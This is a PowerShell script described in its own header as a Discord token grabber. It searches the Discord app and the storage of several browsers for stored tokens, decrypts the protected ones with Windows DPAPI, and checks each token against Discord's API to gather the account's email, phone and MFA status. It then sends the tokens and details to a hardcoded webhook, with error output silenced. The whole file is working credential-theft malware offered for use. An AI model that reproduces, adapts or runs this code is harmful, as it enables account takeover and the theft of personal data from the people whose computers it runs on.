# language: PowerShell 5.1, file: grab.ps1, target: Windows 10/11
# Discord token grabber: scans app + browser leveldb, DPAPI-decrypts dQw4w9WgXcQ: blobs,
# validates each token against /users/@me, posts account + token to webhook
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Add-Type -AssemblyName System.Security

$dc = $env:DC
if ([string]::IsNullOrWhiteSpace($dc)) { $dc = 'https://discord.com/api/webhooks/1583496989260124272/6ueU748PcPuMDJPYMjWLWtsU51ISvwkL0WrDQJqje2eLCTBvW3rl_TIZnWvTHSVDF5b1' }

$found = @{}

function Scan-Bytes([string]$path, [string]$source) {
    try { $txt = [Text.Encoding]::GetEncoding(28591).GetString([IO.File]::ReadAllBytes($path)) } catch { return }
    # electron safeStorage blob: dQw4w9WgXcQ: + base64(DPAPI)
    foreach ($m in [regex]::Matches($txt, 'dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,400})')) {
        try {
            $raw = [Convert]::FromBase64String($m.Groups[1].Value)
            $plain = [System.Security.Cryptography.ProtectedData]::Unprotect($raw, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
            $t = [Text.Encoding]::UTF8.GetString($plain)
            if (($t -match '^[\w-]{24,26}\.[\w-]{6}\.[\w-]{27,40}$' -or $t -match '^mfa\.[\w-]{80,90}$') -and -not $found.ContainsKey($t)) {
                $found[$t] = $source
            }
        } catch {}
    }
    # legacy plaintext tokens still sitting in old leveldb segments
    foreach ($m in [regex]::Matches($txt, '(?<![A-Za-z0-9_-])(mfa\.[A-Za-z0-9_-]{80,90}|[A-Za-z0-9_-]{24,26}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,40})(?![A-Za-z0-9_-])')) {
        if (-not $found.ContainsKey($m.Value)) { $found[$m.Value] = $source }
    }
}

$roots = @(
    @{ n = 'discord';      p = "$env:APPDATA\discord\Local Storage\leveldb" },
    @{ n = 'discord-ptb';  p = "$env:APPDATA\discordptb\Local Storage\leveldb" },
    @{ n = 'discord-canary'; p = "$env:APPDATA\discordcanary\Local Storage\leveldb" },
    @{ n = 'chrome';       p = "$env:LOCALAPPDATA\Google\Chrome\User Data" },
    @{ n = 'edge';         p = "$env:LOCALAPPDATA\Microsoft\Edge\User Data" },
    @{ n = 'brave';        p = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data" },
    @{ n = 'opera';        p = "$env:APPDATA\Opera Software\Opera Stable" },
    @{ n = 'opera-gx';     p = "$env:APPDATA\Opera Software\Opera GX Stable" },
    @{ n = 'vivaldi';      p = "$env:LOCALAPPDATA\Vivaldi\User Data" }
)

foreach ($r in $roots) {
    if (-not (Test-Path $r.p)) { continue }
    $dirs = @()
    $direct = Join-Path $r.p 'Local Storage\leveldb'
    if (Test-Path $direct) { $dirs += $direct }
    Get-ChildItem $r.p -Directory | Where-Object { $_.Name -eq 'Default' -or $_.Name -like 'Profile *' } | ForEach-Object {
        $ld = Join-Path $_.FullName 'Local Storage\leveldb'
        if (Test-Path $ld) { $dirs += $ld }
    }
    foreach ($d in $dirs) {
        Get-ChildItem $d -File | ForEach-Object { Scan-Bytes $_.FullName $r.n }
    }
}

# firefox localStorage sqlite
$ff = Join-Path $env:APPDATA 'Mozilla\Firefox\Profiles'
if (Test-Path $ff) {
    Get-ChildItem $ff -Directory | ForEach-Object {
        $base = Join-Path $_.FullName 'storage\default'
        if (-not (Test-Path $base)) { return }
        Get-ChildItem $base -Directory | Where-Object { $_.Name -like '*discord*' } | ForEach-Object {
            Get-ChildItem $_.FullName -Recurse -File | ForEach-Object { Scan-Bytes $_.FullName 'firefox' }
        }
    }
}

$lines = New-Object System.Collections.Generic.List[string]
foreach ($t in @($found.Keys)) {
    try {
        $u = Invoke-RestMethod -Uri 'https://discord.com/api/v10/users/@me' -Headers @{ Authorization = $t; 'User-Agent' = 'Mozilla/5.0' } -UseBasicParsing -TimeoutSec 15
        $lines.Add(("[{0}] {1}#{2}  email: {3}  phone: {4}  mfa: {5}  id: {6}`ntoken: {7}" -f $found[$t], $u.username, $u.discriminator, $u.email, $u.phone, $u.mfa_enabled, $u.id, $t))
    } catch {
        $lines.Add(("[{0}] invalid or revoked`ntoken: {1}" -f $found[$t], $t))
    }
    Start-Sleep -Milliseconds 400
}
if ($lines.Count -eq 0) { $lines.Add('no tokens found on ' + $env:COMPUTERNAME) }

$msg = ($lines -join "`n`n")
for ($i = 0; $i -lt $msg.Length; $i += 1800) {
    $len = [Math]::Min(1800, $msg.Length - $i)
    $body = @{ content = ('**' + $env:COMPUTERNAME + '** / ' + $env:USERNAME + "`n" + $msg.Substring($i, $len)); username = 'stylx0658' } | ConvertTo-Json -Compress
    try { Invoke-RestMethod -Uri $dc -Method Post -ContentType 'application/json' -Body $body -UseBasicParsing -TimeoutSec 30 | Out-Null } catch {}
    Start-Sleep -Milliseconds 700
}